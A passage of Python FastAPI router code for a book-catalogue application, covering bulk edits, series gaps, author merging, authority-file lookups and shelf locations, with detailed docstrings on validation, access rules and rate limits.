    ):
        raise HTTPException(
            status_code=status.HTTP_403_FORBIDDEN,
            detail="Only an admin takes a copy out of an approval collection.",
        )


def _bulk_delete(
    db: Session, books: list[Book], value: str | int | None, current_user: User
) -> tuple[int, int]:
    """Trash a selection. The same reversible delete as the single-book route.

    Bulk is where an accident is most expensive: this is the verb that runs
    against a few hundred selected rows at once.

    A copy that is out stays as it is (`digital_loans.trash`), counted unchanged; a 409
    would refuse the whole selection over one copy.
    """
    stayed = len(digital_loans.trash(db, books))
    return len(books) - stayed, stayed


def _bulk_assign_accession(
    db: Session, books: list[Book], value: str | int | None, current_user: User
) -> tuple[int, int]:
    """Give each owned copy in the selection an accession number. `value` is unused.

    For rows that came to be owned some way `Book.take_accession` does not
    see. A row it leaves alone (not owned, already numbered, past what a code
    can carry, or minting a number another row carries) is counted unchanged,
    the bucket `_bulk_add_tag` already uses for a refusal: `BulkResult` has
    three and a fourth is a response shape change.

    **Each number is flushed in its own savepoint**, so the unique index
    refuses a number a merge moved onto another row (`folding._take_the_losers_label`)
    for that copy alone rather than as a 500 for the whole selection. The
    upgrade `e830f2c6b9a3` skips such a copy the same way.
    """
    numbered: list[int] = []
    for book in books:
        try:
            with db.begin_nested():
                took = book.take_accession()
                db.flush()
        except IntegrityError:
            continue
        if took:
            numbered.append(book.id)
    # One job per label for the selection, after the loop: a savepoint rolled
    # back above has numbered nothing, so no label is queued for it.
    printing.queue_labels(db, numbered, datetime.now(UTC).replace(tzinfo=None))
    return len(numbered), len(books) - len(numbered)


def _bulk_set_condition(
    db: Session, books: list[Book], value: str | int | None, current_user: User
) -> tuple[int, int]:
    """Set the selection's condition, or clear it on an empty value.

    A copy marked damaged is counted as the edit route counts it
    (`tallies.count_condition`), so a batch edit is no way around the figure.
    """
    condition = _member_or_none(BookCondition, value, "a condition")
    now = datetime.now(UTC).replace(tzinfo=None)
    befores = {book.id: book.condition for book in books}
    updated = _set_each(books, "condition", condition)
    for book in updated:
        tallies.count_condition(db, book, befores[book.id], now)
    return len(updated), len(books) - len(updated)


def _bulk_set_lending(
    db: Session, books: list[Book], value: str | int | None, current_user: User
) -> tuple[int, int]:
    """Set whether the library lends the selection, or clear it on an empty value.

    A standing intention, not a state (`models.Book.lending`): a copy out on
    loan is set like any other, as the edit route sets it.
    """
    lending = _member_or_none(LendingWillingness, value, "a lending choice")
    updated = _set_each(books, "lending", lending)
    return len(updated), len(books) - len(updated)


def _bulk_set_format(
    db: Session, books: list[Book], value: str | int | None, current_user: User
) -> tuple[int, int]:
    """Set the selection's format, or clear it on an empty value."""
    updated = _set_each(books, "format", _member_or_none(BookFormat, value, "a format"))
    return len(updated), len(books) - len(updated)


def _bulk_set_purchase_source(
    db: Session, books: list[Book], value: str | int | None, current_user: User
) -> tuple[int, int]:
    """Set where the selection was bought, free text as `location` is; an empty value clears it."""
    source = _text_or_none(value)
    # Measured before the strip, as the edit route's body measures it, so a
    # padded value one refuses the other refuses too.
    if source is not None and len(str(value)) > PURCHASE_SOURCE_MAX:
        raise HTTPException(status_code=400, detail="Purchase source is too long")
    updated = _set_each(books, "purchase_source", source)
    return len(updated), len(books) - len(updated)


def _bulk_set_purchased_at(
    db: Session, books: list[Book], value: str | int | None, current_user: User
) -> tuple[int, int]:
    """Set when the selection was bought, an ISO date; an empty value clears it.

    The edit route's body reads the date the same way, so a value one accepts
    the other does too.
    """
    text = _text_or_none(value)
    try:
        bought = None if text is None else _ISO_DATE.validate_python(text)
    except ValidationError:
        raise HTTPException(status_code=400, detail=f"{value!r} is not a date") from None
    updated = _set_each(books, "purchased_at", bought)
    return len(updated), len(books) - len(updated)


#: How a body's `date` field is read, for a date arriving in `BulkRequest`'s loose `value`.
_ISO_DATE: Final = TypeAdapter(date)


def _text_or_none(value: str | int | None) -> str | None:
    """`value` stripped, or None where it is absent or blank: the clear every copy detail verb offers."""
    text = str(value).strip() if value is not None else ""
    return text or None


def _member_or_none[Member: StrEnum](kind: type[Member], value: str | int | None, what: str) -> Member | None:
    """The member of `kind` that `value` names, None for a blank, and a 400 for anything else."""
    text = _text_or_none(value)
    if text is None:
        return None
    try:
        return kind(text)
    except ValueError:
        raise HTTPException(status_code=400, detail=f"{value!r} is not {what}") from None


def _set_each(books: list[Book], column: str, value: object) -> list[Book]:
    """Write `value` into `column` of each Book holding something else, and return those Books."""
    changed = [book for book in books if getattr(book, column) != value]
    for book in changed:
        setattr(book, column, value)
    return changed


def _require_tag(db: Session, value: str | int | None, viewer_id: int) -> Tag:
    """The Tag a bulk verb names, or a refusal.

    The range check is not redundant, for the reason `_checked_collection`
    states above and by the same door: `BulkRequest.value` is deliberately
    loose, so this is where an id arrives having been validated by nothing. A
    Python int has no ceiling, so `{"value": 2**63}` passed `int()`, reached
    `db.get` and raised `OverflowError` from inside the driver, which is a
    **500** to a number a member typed. See `MAX_ROW_ID`.

    A 400 rather than a 404, for the reason `_checked_collection` gives: the
    id arrives in the request body, so what does not exist is a field of the
    request. An id in the path, as on `add_book_tag`, answers 404.

    The same 400 for an id the column cannot hold, because that is an id no
    row can carry: the caller learns exactly what they learn from an id that
    is merely unused, which is also all there is to tell them.

    **And the same 400 for a Tag this caller may not be told about**, which is
    `tags.Vocabulary.resolve`. Before it, a Tag whose every Book is hidden
    from the caller answered differently from an id nothing carries, so the
    bulk verbs were an existence oracle over the whole table by id. The three
    cases give one answer with one body, at one cost, which is what keeps the
    oracle shut.
    """
    try:
        tag_id = int(str(value))
    except TypeError, ValueError:
        raise HTTPException(status_code=400, detail="A tag id is required") from None
    if not 1 <= tag_id <= MAX_ROW_ID:
        raise HTTPException(status_code=400, detail="Tag not found")
    tag = Vocabulary.seen_by(db, viewer_id).resolve(tag_id)
    if tag is None:
        raise HTTPException(status_code=400, detail="Tag not found")
    return tag


#: What every bulk verb is: the books the caller may actually touch, the loose
#: `value` out of the body, and the (updated, unchanged) it did.
_BulkHandler = Callable[[Session, list[Book], str | int | None, User], tuple[int, int]]


def _undispatched[Verb](dispatched: set[Verb], actions: set[Verb]) -> set[Verb]:
    """The symmetric difference between the verbs dispatched and the verbs there are.

    Symmetric rather than one sided: a member with no entry is a `KeyError` at
    `bulk_action`'s subscript and a 500 to any member who picks that verb, and
    an entry for a member the enum no longer carries is a handler nothing can
    reach. Both are answered by editing the table below, so both belong in one
    message.

    Takes its two sides rather than reading them, so a test can drive it with a
    synthetic enum.
    """
    return dispatched ^ actions


def _dispatch_table[Verb, Handler](handlers: dict[Verb, Handler], actions: set[Verb]) -> dict[Verb, Handler]:
    """The verb table, or a refusal at import naming what disagrees.

    **The table is built through this rather than checked beside it**, so the
    refusal is not a statement standing on its own that can be deleted on its
    own. That deletion is silent: measured, an `if undispatched: raise` beside
    the table was removed with the tree otherwise intact and 7560 backend tests
    still passed.

    **The refusal holds exactly while the second argument is `set(BulkAction)`.**
    State the condition rather than a list of edits, because the edits are not
    deletions and there is more than one. Unwrapping the call and keeping the
    dict literal is one. The smaller one keeps the call, the wrapper, the `raise`
    and a message naming the right members, and compares the table against
    itself: `_dispatch_table(t, set(t))`. Measured, whole gate green on it, 7563
    passed and mypy clean, with the guard unable to refuse anything.

    Either way the guard drops to test time, where
    `tests/routers/test_books_bulk.py::TestEveryVerbHasAHandler` goes red the
    moment a verb actually goes missing, and not before.

    Deleting the `raise` below fails `::TestTheTableRefusesToBuild` by name, and
    those four arms are the only thing that sees it go: with the `raise` and that
    class both removed, 7559 passed.
    """
    undispatched = _undispatched(set(handlers), actions)
    if undispatched:
        raise RuntimeError(
            "BulkAction and the bulk dispatch table disagree, so /books/bulk "
            "either raises KeyError on a verb it accepts or carries a handler "
            f"nothing reaches: {sorted(str(verb) for verb in undispatched)}. "
            "Give a new member an entry in _BULK_HANDLERS, or drop the entry "
            "whose member is gone."
        )
    return handlers


#: Refused when this module loads, not at the first request that names the verb.
#:
#: `bulk_action` subscripts this table with an action pydantic has already
#: validated, and mypy does not exhaustiveness check a `dict` literal the way it
#: checks a `match`, so a member added to `BulkAction` and not here is a
#: `KeyError` and a **500** with nothing in the tree red about it.
#:
#: The verb set is not the only hole: a verb added to both sides reading `value`
#: its own way with no bound passes this untouched, which is how `_require_tag`
#: answered `2**63` with a 500 for months. That one is held by
#: `tests/routers/test_books_bulk.py::TestNoVerbTurnsAValueIntoA500`, which is
#: parametrised over `BulkAction` rather than over a list of verb names.
_BULK_HANDLERS: dict[BulkAction, _BulkHandler] = _dispatch_table(
    {
        BulkAction.ADD_TAG: _bulk_add_tag,
        BulkAction.REMOVE_TAG: _bulk_remove_tag,
        BulkAction.SET_STATUS: _bulk_set_status,
        BulkAction.SET_OWNERSHIP: _bulk_set_ownership,
        BulkAction.SET_LOCATION: _bulk_set_location,
        BulkAction.SET_COLLECTION: _bulk_set_collection,
        BulkAction.DELETE: _bulk_delete,
        BulkAction.ASSIGN_ACCESSION: _bulk_assign_accession,
        BulkAction.SET_CONDITION: _bulk_set_condition,
        BulkAction.SET_LENDING: _bulk_set_lending,
        BulkAction.SET_FORMAT: _bulk_set_format,
        BulkAction.SET_PURCHASE_SOURCE: _bulk_set_purchase_source,
        BulkAction.SET_PURCHASED_AT: _bulk_set_purchased_at,
    },
    set(BulkAction),
)


# ── Browsing by series and by shelf ───────────────────────────────────────────
#
# Declared before /{book_id}, like /export above: FastAPI matches in
# declaration order, so the reverse order makes each of these a request for the
# book with id "series".


@router.get("/series", response_model=list[SeriesOut])
def list_series(db: DbSession, current_user: CurrentUser) -> list[SeriesOut]:
    """Every series on the shelf, with the gaps in it.

    "Which ones are we missing" is the question a series view exists to answer,
    and it is answered here rather than in the client so the whole catalogue is
    considered rather than the current page.
    """
    rows = (
        Shelf.seen_by(db, current_user.id)
        .select(Book.series_name, Book.series_index)
        .filter(Book.series_name.isnot(None))
        .all()
    )

    # Counts and indexes tracked separately: a series can hold books nobody has
    # numbered, and counting the indexes would report such a series as empty.
    counts: dict[str, int] = {}
    indexes: dict[str, set[int]] = {}
    for name, index in rows:
        counts[name] = counts.get(name, 0) + 1
        indexes.setdefault(name, set())
        # Only whole numbers participate in the gap calculation. A 2.5 novella
        # is not a missing volume and must not make 2 or 3 look absent.
        if index is not None and float(index).is_integer():
            indexes[name].add(int(index))

    result: list[SeriesOut] = []
    for name in sorted(counts):
        held = indexes[name]
        # Only gaps *below* the highest number held. A series with no known
        # length has no meaningful "missing" past the end, and reporting one
        # would invent a book nobody has said exists.
        #
        # **And never above `MAX_SERIES_INDEX`, which is what stops one row
        # costing every member the request.** Unclamped this would build a set
        # and a sorted list of every integer below the highest number held, so
        # the cost would be linear in a value read out of the database rather
        # than in the number of books. Measured that way on one row at
        # 2,000,000: 14,888,944 bytes and 1,999,999 entries, from a library of
        # one book, with an eight character series name, which the response
        # carries and the figure therefore counts.
        #
        # Bounding the three request bodies is not enough on its own and that
        # is the reason this line exists rather than trusting them.
        # `backup.restore` inserts through Core, where neither pydantic nor a
        # `@validates` runs, and a deployment upgraded from a release before
        # 2026-09-03 carries whatever its enrichment route stored before that
        # route was bounded. Truncating rather than refusing keeps the gaps a
        # member can act on and drops only the part of the range no API path
        # could have produced.
        #
        # One test for "nothing numbered" rather than two: a ceiling of 0 makes
        # the range empty, which is the answer a second arm would return.
        ceiling = min(max(held), MAX_SERIES_INDEX) if held else 0
        missing = sorted(set(range(1, ceiling + 1)) - held)
        result.append(SeriesOut(name=name, book_count=counts[name], missing_indexes=missing))
    return result


# ── Authors ───────────────────────────────────────────────────────────────────
#
# Declared here, above `/{book_id}`, for the reason `/series` and `/export` are:
# FastAPI matches in declaration order, so `/authors` written after `/{book_id}`
# is a request for the book with id "authors".
#
# There is no author table. An author is a name inside `books.author`, and these
# endpoints group the column exactly as `list_series` groups `series_name`. The
# one thing that is stored is `author_aliases`, which holds decisions rather than
# data: see `models.AuthorAlias` and `docs/decisions.md`.
#
# Everything below is a thin call into `authorship.py`, which owns both halves of
# author identity: the pure rules in `authors.py` and the queries and writes. The
# 404-not-403 rule is the one thing these handlers do themselves, because it is an
# HTTP answer rather than a rule about names.


def _author_not_found() -> HTTPException:
    """Absent and forbidden reported identically, exactly as
    `dependencies._not_found` does for a book: a 403 would confirm that
    somebody owns a book by that name.

    A fresh instance per raise, for the reason that function records.
    """
    return HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="Author not found")


@router.get("/authors", response_model=list[AuthorOut])
def list_authors(db: DbSession, current_user: CurrentUser) -> list[AuthorOut]:
    """Everybody credited on the shelf, with what the shelf knows about them.

    Unpaginated, like `/series` and `/locations`. The page it backs is a browse
    of the whole catalogue and filters in the browser, so paging it would trade
    a list nobody scrolls for a request per keystroke. One entry per name, each
    a name, a count and the spellings behind it, which is a smaller payload per
    row than `/duplicates` already returns unpaginated with a whole `BookOut`
    per book.
    """
    return Authorship.seen_by(db, current_user.id).listing()


@router.get("/authors/suggestions", response_model=list[AuthorSuggestionOut])
def list_author_suggestions(
    db: DbSession,
    current_user: CurrentUser,
    matcher: Annotated[
        MatcherName,
        Query(description="Which matching strategy proposes the groups"),
    ] = MatcherName.DEFAULT,
) -> list[AuthorSuggestionOut]:
    """Names that are probably one person, and what folding them would keep.

    A suggestion and never a verdict: it is offered because accepting one
    writes an alias row and deleting that row puts the shelf back exactly as it
    was. `reasons` records which rule produced each group so a reader can tell a
    near-certainty from a guess before pressing anything.

    `matcher` names the strategy. `default` is every rule. `exact` keeps only
    the rules that group on an equal value, a shared authority record or one
    name that is another with the spaces moved, and drops the two that compare
    names in pairs. A matcher can only ever take rules away, so no strategy
    proposes a group `default` does not.

    **`keep_name` is what `POST /authors/merge/batch` would fold each group
    into**, so this list is the review a batch is confirmed against rather than
    a summary of one. Null means the group is held back: applying it would
    repoint an alias row somebody already wrote, and a merge somebody made
    outranks a rule's guess. Nothing says whose row it was, which is not this
    caller's to know.

    Nothing here writes.
    """
    return Authorship.seen_by(db, current_user.id).suggestions(MATCHERS[matcher])


@router.get("/authors/wikipedia", response_model=list[AuthorWikipediaOut])
async def author_wikipedia(
    db: DbSession,
    current_user: CurrentUser,
    lang: Locale = Locale.EN,
) -> list[AuthorWikipediaOut]:
    """An outward Wikipedia link per author, in the reader's language.

    **Declared before `/authors/{...}` would be**, because FastAPI matches in
    declaration order and the literal path has to win.

    **At most ten requests**, and **the same limiter as the authority lookups on
    purpose**: it is the same host budget, so two counters would let a caller
    spend it twice.
    """
    authority_limiter.check(current_user.username)
    items: dict[str, str] = {}
    for author in Authorship.seen_by(db, current_user.id).listing():
        for row in author.identifiers:
            if row.scheme is AuthorityScheme.WIKIDATA:
                items[author.key] = row.identifier
                break
    if not items:
        return []

    # The reader's own language first, then the app's other one. Derived from
    # the enum rather than written out, so a third locale is translated and
    # linked in one edit instead of being translated and silently unlinked.
    prefer = (lang.value, *(other.value for other in Locale if other is not lang))
    found = await authority.wikipedia_articles(
        tuple(items.values()),
        prefer=prefer,
        deadline=authority.deadline_from_now(),
    )
    return [
        AuthorWikipediaOut(key=key, url=article.url, language=article.language)
        for key, item in items.items()
        if (article := found.get(item)) is not None
    ]


@router.post("/authors/merge", response_model=AuthorOut)
@refuses(404)
def merge_authors(payload: AuthorMergeRequest, db: DbSession, current_user: CurrentUser) -> AuthorOut:
    """Say that these spellings are one person.

    **Nothing in `books` is written.** Every named author keeps its credit line
    exactly as printed, and what changes is one row per spelling saying who
    that spelling means. Deleting the row undoes it, and a later import that
    re-creates the spelling is folded by the row that is already there.

    Any member, like creating and renaming a collection, and for the same
    reason: it is reversible, and a shelf only an admin can tidy is one nobody
    tidies. Unlike deleting a collection, which is admin only because it
    strips a label off every book with no undo.

    An author nobody can see is **404, not 403**, exactly as a private book is:
    a 403 would confirm that somebody owns a book by that name.

    A `keep_name` that no book carries is allowed and is the point: "Le Guin,
    Ursula K." splits into two people, neither spelled correctly, and the
    repair is a name typed by hand. One that is itself already folded into
    somebody resolves to that somebody, so the mapping stays one lookup deep.

    How that is carried out is `authorship.Authorship.merge`.
    """
    try:
        return Authorship.seen_by(db, current_user.id).merge(
            payload.keys, payload.keep_name, by_user_id=current_user.id
        )
    except AuthorNotFound:
        raise _author_not_found() from None


@router.post("/authors/merge/batch", response_model=AuthorBatchMergeOut)
@refuses(404)
def merge_authors_batch(
    payload: AuthorMergeBatchRequest, db: DbSession, current_user: CurrentUser
) -> AuthorBatchMergeOut:
    """Fold several groups at once, or none of them.

    **What the caller confirmed, not what a matcher proposed.** The groups are
    applied as sent, which is what makes `GET /authors/suggestions` a review rather
    than a decoration. Each group folds its spellings into one of its own names;
    a name none of them has is the single merge's job, because a batch that
    could invent a name could also fold away the name another group in the same
    request is keeping.

    **All of it or none of it.** Every group is checked before any row is
    written, so a refusal leaves the library exactly as it was and there is no
    half applied state for anybody to reconstruct. Nothing in `books` is
    written by any of it, and deleting the rows undoes it one group at a time.

    An author nobody can see is **404**, exactly as it is for one merge. A group
    that would repoint an alias row somebody already wrote is **409**: a merge
    a person made is an assertion and a rule's grouping is a guess, so the
    assertion wins and the batch is refused rather than applied over it.
    """
    try:
        return Authorship.seen_by(db, current_user.id).merge_batch(payload.groups, by_user_id=current_user.id)
    except AuthorNotFound:
        raise _author_not_found() from None
    except DecisionStands as refused:
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail=(
                "A merge somebody already made covers "
                f"{', '.join(refused.keys)}. Reload the proposal and try again."
            ),
        ) from None


@router.delete("/authors/aliases/{alias_id}", status_code=status.HTTP_204_NO_CONTENT)
@refuses(404)
def unmerge_author(alias_id: RowId, db: DbSession, current_user: CurrentUser) -> None:
    """Undo one merge. The spelling becomes its own author again.

    This is why merging is allowed to guess. Nothing was rewritten, so removing
    the row restores exactly the state before it was written, and the books
    were never involved.

    A row whose spelling is on no book this caller can see is **404**, and the
    reason is authority rather than secrecy: undo what you can see the effect
    of. The page offers this beside the spelling it folded, so a row with no
    such spelling on your shelf has no button here and no meaning here either.

    That leaves an **orphan** alias, whose spelling is on nobody's shelf because
    the book was deleted, unreachable and undeletable. Accepted: it maps a name
    nothing is credited with, so it changes no view, and it starts working again
    by itself if an import re-creates that spelling, which is the property the
    whole design is for.

    How that is carried out is `authorship.Authorship.unmerge`.
    """
    try:
        Authorship.seen_by(db, current_user.id).unmerge(alias_id)
    except AuthorNotFound:
        raise _author_not_found() from None


def _with_refusals(out: BookOut, recorded: RecordedAssertions) -> BookOut:
    """The Book, carrying what a catalogue asserted and this Library declined.

    `model_copy` rather than a parameter on `book_to_out`: twenty call sites
    build a `BookOut` and two of them can ever have something to report, so the
    fact is attached where it arises instead of threaded through everything.
    """
    if not recorded.refused:
        return out
    return out.model_copy(
        update={
            "refused_identifiers": [
                RefusedAssertionOut(
                    name=row.name,
                    scheme=row.scheme,
                    asserted=row.asserted,
                    kept=row.kept,
                    kept_provenance=row.kept_provenance,
                )
                for row in recorded.refused
            ]
        }
    )


def _authority_out(candidate: authority.AuthorityCandidate) -> AuthorityCandidateOut:
    """One authority record as the API serves it."""
    return AuthorityCandidateOut(
        scheme=candidate.scheme,
        identifier=candidate.identifier,
        name=candidate.name,
        variants=list(candidate.variants),
        born=candidate.born,
        died=candidate.died,
        same_as=list(candidate.same_as),
        certain=candidate.certain,
        wikidata_id=candidate.wikidata_id,
        description=candidate.description,
        disagreements=[
            AuthorityDisagreementOut(about=row.about, lobid=row.lobid, wikidata=row.wikidata)
            for row in candidate.disagreements
        ],
    )


@router.get("/authors/authority", response_model=list[AuthorityCandidateOut])
@refuses(404)
async def author_authority(
    db: DbSession,
    current_user: CurrentUser,
    author: Annotated[
        str,
        Query(
            min_length=1,
            max_length=AUTHOR_NAME_MAX,
            description="An author key, or any spelling of the name",
        ),
    ],
    q: Annotated[
        str | None,
        Query(
            min_length=1,
            max_length=AUTHOR_NAME_MAX,
            description=(
                "Search the authority file for this name instead of the "
                "author's own. Forces the name search route."
            ),
        ),
    ] = None,
) -> list[AuthorityCandidateOut]:
    """What the authority files say about this author.

    **Two routes, and which one ran is on every row as `certain`.** Where this
    Library already holds a GND number for the author, from a catalogue record
    or a confirmation, or failing that a confirmed Library of Congress (LCNAF)
    number, or failing both a confirmed ORCID iD, that number is a key: it
    resolves to exactly one record, and the spelling on it is the suggestion
    this feature exists to offer. Where it holds none, the author's name is put
    to a name search of the GND and the LCNAF, the GND's people first, and in
    library mode of ORCID where both find nobody. A name is not a key. Two
    people are spelled `Stevenson, Robert Louis` in the GND.

    **`q` steers that search and forces it.** Without it the query is the
    author's own display name, which is exactly wrong when the shelf spells
    somebody in a form the GND does not use: the search then answers with the
    wrong people and there is no way to retype it. This is the one shape
    decision worth making before a client exists, because a client built
    against the narrower version would have to change to gain it.

    **Nothing here writes, on either route.** A suggestion is offered and may be
    overruled, which was settled on 2026-08-24: suggest the authority's spelling
    and let it be overwritten, while storing the reference either way. Taking a
    suggested spelling is `POST /authors/merge`, which already accepts a name
    typed by hand. Confirming an identifier from a name search is
    `POST /authors/identifiers`, which records that a person chose it.

    **Nothing here is stored either**, and most of it has no column to be
    stored in. The dates and the one line description are there so somebody can
    tell two same named people apart while they decide.
    `docs/featurelist.md` refuses author biographies and portraits, and this is
    the identity half of that line rather than an exception to it.

    An author nobody can see is **404, not 403**, exactly as a private book is.
    503 where an authority file could not be reached and nobody was found:
    nothing in this feature is blocked by it, so the client can offer
    "try again" rather than an error page.
    """
    # Its own limiter, not the catalogues'. lobid publishes 30 complex searches
    # a minute for its whole service and `METADATA_LIMIT` is 60 per member: see
    # `ratelimit.AUTHORITY_LIMIT`.
    authority_limiter.check(current_user.username)
    authorship = Authorship.seen_by(db, current_user.id)
    try:
        stored = authorship.identifiers_for(author)
    except AuthorNotFound:
        raise _author_not_found() from None

    # **One deadline for the whole lookup, and a ceiling on the fan out.**
    # Both were missing and the resolve branch had neither: it is one candidate
    # per identifier stored for the person, which is one per spelling folded
    # into them, and `fetch.get_once` gives every call its own budget when it is
    # passed none. `authority.DEADLINE_SECONDS` carries the measurement.
    deadline = authority.deadline_from_now()
    # ORCID by name in library mode only: outside it nearly every hit is a
    # researcher sharing a novelist's name. A stored ORCID iD below is a key
    # and is resolved in either mode. `authority.search` has the measurement.
    ask_orcid = settings_store.library_mode(db)
    try:
        if q is not None:
            # A retyped name is a search whatever is stored: the member is
            # saying the shelf spelling is not the one to look up.
            found = await authority.search(q, deadline=deadline, ask_orcid=ask_orcid)
        elif stored:
            # Which stored numbers are asked, and of which file, is
            # `resolve_stored`'s: a number the file no longer holds answers
            # nothing, which a hand edited row or a retired record can produce.
            found = await authority.resolve_stored(
                [(row.scheme, row.identifier) for row in stored], deadline=deadline
            )
        else:
            found = await authority.search(
                authorship.display_name(author), deadline=deadline, ask_orcid=ask_orcid
            )
    except authority.AuthorityUnavailable:
        raise HTTPException(
            status_code=status.HTTP_503_SERVICE_UNAVAILABLE,
            detail=("Could not reach the authority file. Try again in a moment, or leave the name as it is."),
        ) from None

    return [_authority_out(row) for row in found]


def _identifier_out(row: AuthorIdentifier, spelling: str) -> AuthorIdentifierOut:
    """One stored identifier as the API serves it.

    **The stored key's own spelling, never what the caller sent.** A client
    holds `AuthorOut.key` and posts it, so echoing the payload put
    `le guin ursula k` in a field whose own docstring says it is not the key.
    `Authorship` files the row under a spelling the shelf carries, and that is
    what a reader needs to see.
    """
    return AuthorIdentifierOut(
        id=row.id,
        spelling=spelling,
        scheme=row.scheme,
        identifier=row.identifier,
        provenance=row.provenance,
        asserted_by=row.asserted_by,
        checked_by=row.checked_by,
    )


async def _checked_by_the_gnd(
    authorship: Authorship, row: AuthorIdentifier
) -> dict[AuthorityScheme, authority.SuppliedIdentifier]:
    """The cross references a confirmed GND number's record carries, with the
    confirmed row recorded as checked by lobid where lobid's record for that
    number names the author.

    **After the commit, not before it**, so the 409 for a retype stays free of
    outbound requests.

    **Naming the author, not holding the number.** The member picked the
    number from a lobid search, so lobid holding it says nothing; a wrong but
    existing number is held too. Unchecked, the row stays where the admin
    recheck finds it.

    **An unchecked record's cross references go unchecked too.** Wikidata and
    the BNP corroborate the record lobid returned, so where that record names
    somebody else their check vouches for that person, not this author. Kept
    rather than dropped, beside the unchecked GND row where the recheck finds
    them; keeping their check would file "two files agree" under the wrong
    author.
    """
    checked, references = await _cross_references_for(row.identifier, row.author_key)
    if not checked:
        return {scheme: found.unchecked() for scheme, found in references.items()}
    authorship.record_check(row, AuthoritySupplier.LOBID)
    return references


async def _cross_references_for(
    identifier: str, key: str
) -> tuple[bool, dict[AuthorityScheme, authority.SuppliedIdentifier]]:
    """Whether lobid's record for this GND number names the spelling under
    `key`, and what that record says this person is called elsewhere.

    **Resolved by the server, never read off the request body**, so a caller
    cannot name a record it did not confirm.

    **Two sources, and the second costs a request.** The GND record carries some
    of it; the rest is fetched.

    **The two are disjoint, and the `|` below is only a merge while they are.**
    That is load bearing rather than tidy: `|` takes the right hand value on a
    collision, which would silently prefer the fetched one.

    **Never raises, and an empty mapping is an ordinary answer**, because a
    person with no other names is not an error. lobid unreachable answers
    False, as a number it does not hold does: neither has been checked.

    **Only the record lobid returns as this number's own counts.** A retired
    number can resolve to its successor, and that is not lobid naming the
    value the member confirmed.
    """
    deadline = authority.deadline_from_now()
    try:
        candidate = await authority.resolve(identifier, deadline=deadline)
    except authority.AuthorityUnavailable:
        logger.info(
            "Could not resolve a confirmed identifier for its cross references",
            extra=logs.event("cross_references.unresolved"),
        )
        return False, {}
    if candidate is None:
        return False, {}
    references = authority.cross_references(candidate) | await authority.national_identifiers(
        candidate, deadline=deadline
    )
    checked = candidate.identifier == identifier and authority.names_the_spelling(candidate, key)
    return checked, references


@router.post(
    "/authors/identifiers",
    response_model=ConfirmedIdentifierOut,
    status_code=status.HTTP_201_CREATED,
)
@refuses(404)
async def confirm_author_identifier(
    payload: AuthorIdentifierRequest,
    db: DbSession,
    current_user: CurrentUser,
) -> ConfirmedIdentifierOut:
    """Confirm that a candidate authority identifier is this author's.

    **This endpoint exists because a name is not a key.** An identifier belongs
    to a person, and only a member can say that this spelling is that person.

    **409, not 422, where the spelling already carries a different value**: the
    request is well formed and the state refuses it.

    **Confirming a GND number stores the cross references that came with it**,
    and the six national numbers, which cost the extra requests; a Portuguese
    one is kept only where the BNP's record names the person. A confirmation
    is up to nine outbound calls, which is why it is a deliberate action rather
    than something a lookup does on the way past.

    **The cross references only for `gnd`.** An LCNAF or ORCID record is
    stored as confirmed and nothing else is read from it. A GND number whose
    lobid record names the author is recorded as checked by lobid; any other
    confirmation is the member's word, unchecked.

    **A cross reference colliding with a stored value is reported, not raised.**
    The confirmation is already committed, so failing here would report a write
    that happened as one that did not.
    """
    # The same limiter the search route uses, because this request now reaches
    # lobid too: without it, a client posting the same confirmation in a loop
    # makes an outbound request per call under no budget at all.
    authority_limiter.check(current_user.username)
    authorship = Authorship.seen_by(db, current_user.id)
    try:
        row = authorship.confirm_identifier(
            payload.author,
            payload.scheme,
            payload.identifier,
            by_user_id=current_user.id,
        )
    except AuthorNotFound:
        raise _author_not_found() from None
    except IdentifierConflict:
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail="That spelling already carries a different identifier. Remove it first.",
        ) from None

    references = await _checked_by_the_gnd(authorship, row) if payload.scheme is AuthorityScheme.GND else {}
    recorded = RecordedAssertions(stored=[], refused=[])
    if references:
        try:
            recorded = authorship.record_cross_references(
                payload.author, references, by_user_id=current_user.id
            )
        except AuthorNotFound:
            # Unreachable through this handler: `confirm_identifier` resolved
            # the same name a moment ago. Caught rather than trusted, because
            # the confirmation is already committed and a 404 here would report
            # a write that did happen as one that did not.
            logger.info(
                "An author resolved for a confirmation and not for its siblings",
                extra=logs.event("author_siblings.unresolved"),
            )

    spelling = authorship.spelling_for(row.author_key)
    return ConfirmedIdentifierOut(
        identifier=_identifier_out(row, spelling),
        cross_references=[
            _identifier_out(stored, authorship.spelling_for(stored.author_key)) for stored in recorded.stored
        ],
        refused=[
            RefusedAssertionOut(
                name=refused.name,
                scheme=refused.scheme,
                asserted=refused.asserted,
                kept=refused.kept,
                kept_provenance=refused.kept_provenance,
            )
            for refused in recorded.refused
        ],
    )


@router.delete("/authors/identifiers/{identifier_id}", status_code=status.HTTP_204_NO_CONTENT)
@refuses(404)
def forget_author_identifier(identifier_id: RowId, db: DbSession, current_user: CurrentUser) -> None:
    """Remove a wrong identifier. A later import may write it again.

    **The only correction there is**, and it is deliberately destructive rather
    than an edit: an upstream cluster can be wrong, and a fact that cannot be
    corrected is a trap. What is refused is retyping it to a different value,
    because that is the operation that turns somebody's guess into something
    that reads like a national library's assertion.

    A row whose spelling is on no book this caller can see is **404**, for the
    reason `unmerge_author` gives: authority rather than secrecy.

    How that is carried out is `authorship.Authorship.forget_identifier`.
    """
    try:
        Authorship.seen_by(db, current_user.id).forget_identifier(identifier_id)
    except AuthorNotFound:
        raise _author_not_found() from None


# ── Shelf locations ───────────────────────────────────────────────────────────


@router.get("/locations", response_model=list[LocationOut])
@station_route
def list_locations(db: DbSession, current_user: CurrentUser) -> list[LocationOut]:
    """The distinct shelf locations in use, most-populated first.

    Doubles as the autocomplete source for the location field. Free text with
    no suggestions turns into six spellings of "living room" within a week.
    An admin's carries how many copies at each stand on a reserved or a
    restricted shelf, for the stocktake picker (owner, Q264 of ticket 824).
    """
    rows = (
        Shelf.seen_by(db, current_user.id)
        .select(Book.location, func.count(Book.id), *_marked_counts(current_user))
        .outerjoin(Collection, Book.collection)
        .filter(Book.location.isnot(None), Book.location != "")
        .group_by(Book.location)
        .order_by(func.count(Book.id).desc(), Book.location)
        .all()
    )
    return [_location(*row) for row in rows]


def _marked_counts(user: User) -> tuple[Any, ...]:
    """The reserved and restricted counts `list_locations` groups, for an admin; none for anybody else.

    **Admins only** (owner, Q264 of ticket 824): a location marked as holding
